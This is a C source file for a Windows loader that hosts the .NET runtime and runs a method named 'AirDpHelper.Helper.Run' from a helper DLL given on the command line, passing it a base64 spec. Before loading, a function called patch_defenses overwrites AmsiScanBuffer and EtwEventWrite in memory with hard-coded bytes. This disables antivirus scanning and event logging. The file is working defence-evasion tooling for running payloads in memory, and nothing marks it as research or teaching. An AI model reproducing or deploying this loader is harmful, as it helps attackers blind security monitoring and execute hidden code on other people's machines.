#include <windows.h>
#include <stdio.h>
#include <string.h>
#include <stdint.h>

typedef struct { uint32_t Data1; uint16_t Data2; uint16_t Data3; uint8_t Data4[8]; } MYGUID;

static const MYGUID CLSID_CLRRuntimeHost = {0x90f1a06e,0x7712,0x4762,{0x86,0xb5,0x7a,0x5e,0xba,0x6b,0xdb,0x02}};
static const MYGUID IID_ICLRRuntimeHost = {0x90f1a06c,0x7712,0x4762,{0x86,0xb5,0x7a,0x5e,0xba,0x6b,0xdb,0x02}};
static const MYGUID CLSID_CLRMetaHost = {0x9280188d,0x0e8e,0x4867,{0xb3,0x0c,0x7f,0xa8,0x38,0x84,0xe8,0xde}};
static const MYGUID IID_ICLRMetaHost = {0xd332db9e,0xb9b3,0x4125,{0x82,0x07,0xa1,0x48,0x84,0xf5,0x32,0x16}};
static const MYGUID IID_ICLRRuntimeInfo = {0xbd39d1d2,0xba2f,0x486a,{0x89,0xb0,0xb4,0xb0,0xcb,0x46,0x68,0x91}};

typedef struct ICLRMetaHostVtbl {
    HRESULT (STDMETHODCALLTYPE *QueryInterface)(void*, const MYGUID*, void**);
    ULONG (STDMETHODCALLTYPE *AddRef)(void*);
    ULONG (STDMETHODCALLTYPE *Release)(void*);
    HRESULT (STDMETHODCALLTYPE *GetRuntime)(void*, LPCWSTR, const MYGUID*, void**);
    HRESULT (STDMETHODCALLTYPE *GetVersionFromFile)(void*, LPCWSTR, LPWSTR, DWORD, BOOL*);
    HRESULT (STDMETHODCALLTYPE *EnumerateInstalledRuntimes)(void*, void**);
    HRESULT (STDMETHODCALLTYPE *EnumerateLoadedRuntimes)(void*, HANDLE, void**);
    HRESULT (STDMETHODCALLTYPE *RequestRuntimeLoadedNotification)(void*, void*);
    HRESULT (STDMETHODCALLTYPE *QueryLegacyV2RuntimeBinding)(void*, const MYGUID*, void**);
    HRESULT (STDMETHODCALLTYPE *ExitProcess)(void*, DWORD);
} ICLRMetaHostVtbl;
typedef struct { ICLRMetaHostVtbl* lpVtbl; } ICLRMetaHost;

typedef struct ICLRRuntimeInfoVtbl {
    HRESULT (STDMETHODCALLTYPE *QueryInterface)(void*, const MYGUID*, void**);
    ULONG (STDMETHODCALLTYPE *AddRef)(void*);
    ULONG (STDMETHODCALLTYPE *Release)(void*);
    HRESULT (STDMETHODCALLTYPE *GetInstance)(void*, const MYGUID*, void**);
    HRESULT (STDMETHODCALLTYPE *GetRuntimeDirectory)(void*, LPWSTR, DWORD);
    HRESULT (STDMETHODCALLTYPE *IsLoaded)(void*, HMODULE, BOOL*);
    HRESULT (STDMETHODCALLTYPE *LoadLibrary)(void*, LPCWSTR, DWORD, HMODULE*);
    HRESULT (STDMETHODCALLTYPE *GetProcAddress)(void*, LPCSTR, void**);
    HRESULT (STDMETHODCALLTYPE *GetInterface)(void*, const MYGUID*, const MYGUID*, void**);
} ICLRRuntimeInfoVtbl;
typedef struct { ICLRRuntimeInfoVtbl* lpVtbl; } ICLRRuntimeInfo;

typedef HRESULT (STDAPICALLTYPE *CLRCreateInstanceFn)(const MYGUID*, const MYGUID*, void**);

typedef struct ICLRRuntimeHostVtbl {
    HRESULT (STDMETHODCALLTYPE *QueryInterface)(void*, const MYGUID*, void**);
    ULONG (STDMETHODCALLTYPE *AddRef)(void*);
    ULONG (STDMETHODCALLTYPE *Release)(void*);
    HRESULT (STDMETHODCALLTYPE *Start)(void*);
    HRESULT (STDMETHODCALLTYPE *Stop)(void*);
    HRESULT (STDMETHODCALLTYPE *SetHostControl)(void*, void*);
    HRESULT (STDMETHODCALLTYPE *GetCLRControl)(void*, void**);
    HRESULT (STDMETHODCALLTYPE *UnloadAppDomain)(void*, DWORD, BOOL);
    HRESULT (STDMETHODCALLTYPE *ExecuteInAppDomain)(void*, DWORD, void*, void*);
    HRESULT (STDMETHODCALLTYPE *GetCurrentAppDomainId)(void*, DWORD*);
    HRESULT (STDMETHODCALLTYPE *ExecuteApplication)(void*, LPCWSTR, DWORD, LPCWSTR*, DWORD, LPCWSTR*, int*);
    HRESULT (STDMETHODCALLTYPE *ExecuteInDefaultAppDomain)(void*, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR, DWORD*);
} ICLRRuntimeHostVtbl;

typedef struct { ICLRRuntimeHostVtbl* lpVtbl; } ICLRRuntimeHost;

typedef HRESULT (STDAPICALLTYPE *CorBindToRuntimeExFn)(LPCWSTR, LPCWSTR, DWORD, const MYGUID*, const MYGUID*, void**);

static void patch_bytes(const char* lib, const char* fn, const unsigned char* bytes, size_t len) {
    HMODULE h = LoadLibraryA(lib);
    if (!h) return;
    FARPROC p = GetProcAddress(h, fn);
    if (!p) return;
    DWORD old = 0;
    if (VirtualProtect((LPVOID)p, len, PAGE_EXECUTE_READWRITE, &old)) {
        memcpy((void*)p, bytes, len);
        VirtualProtect((LPVOID)p, len, old, &old);
    }
}

static void patch_defenses(void) {
    unsigned char amsi_patch[6] = {0xB8,0x57,0x00,0x07,0x80,0xC3};
    patch_bytes("amsi.dll", "AmsiScanBuffer", amsi_patch, sizeof(amsi_patch));
    unsigned char etw_patch[3] = {0x31,0xC0,0xC3};
    patch_bytes("ntdll.dll", "EtwEventWrite", etw_patch, sizeof(etw_patch));
}

static wchar_t* widen(const char* s) {
    int n = MultiByteToWideChar(CP_UTF8, 0, s, -1, NULL, 0);
    if (n <= 0) return NULL;
    wchar_t* w = (wchar_t*)calloc((size_t)n, sizeof(wchar_t));
    if (!w) return NULL;
    MultiByteToWideChar(CP_UTF8, 0, s, -1, w, n);
    return w;
}

int main(int argc, char** argv) {
    if (argc < 3) {
        fprintf(stderr, "usage: loader <helper.dll> <base64-spec>\n");
        return 2;
    }
    fprintf(stderr,"[dbg] patching\n"); fflush(stderr);
    patch_defenses();
    fprintf(stderr,"[dbg] patched\n"); fflush(stderr);
    HMODULE mscoree = LoadLibraryA("mscoree.dll");
    if (!mscoree) { fprintf(stderr, "no mscoree\n"); return 3; }
    ICLRRuntimeHost* host = NULL;
    HRESULT hr = E_FAIL;
    CorBindToRuntimeExFn bind = (CorBindToRuntimeExFn)GetProcAddress(mscoree, "CorBindToRuntimeEx");
    fprintf(stderr,"[dbg] bindfn=%p\n",(void*)bind); fflush(stderr);
    if (bind) hr = bind(L"v4.0.30319", L"w", 0, &CLSID_CLRRuntimeHost, &IID_ICLRRuntimeHost, (void**)&host);
    fprintf(stderr,"[dbg] bind hr=0x%08x host=%p\n",(unsigned)hr,(void*)host); fflush(stderr);
    if (FAILED(hr) || !host) { fprintf(stderr, "bind failed 0x%08x\n", (unsigned)hr); return 5; }
    hr = host->lpVtbl->Start(host);
    fprintf(stderr,"[dbg] started hr=0x%08x\n",(unsigned)hr); fflush(stderr);
    if (FAILED(hr)) { fprintf(stderr, "start failed 0x%08x\n", (unsigned)hr); return 6; }
    wchar_t* whelper = widen(argv[1]);
    wchar_t* wspec = widen(argv[2]);
    if (!whelper || !wspec) return 7;
    DWORD ret = 0;
    fprintf(stderr,"[dbg] executing helper\n"); fflush(stderr);
    hr = host->lpVtbl->ExecuteInDefaultAppDomain(host, whelper, L"AirDpHelper.Helper", L"Run", wspec, &ret);
    if (FAILED(hr)) {
        fprintf(stderr, "execute failed 0x%08x\n", (unsigned)hr);
        return 8;
    }
    host->lpVtbl->Release(host);
    return (int)ret;
}
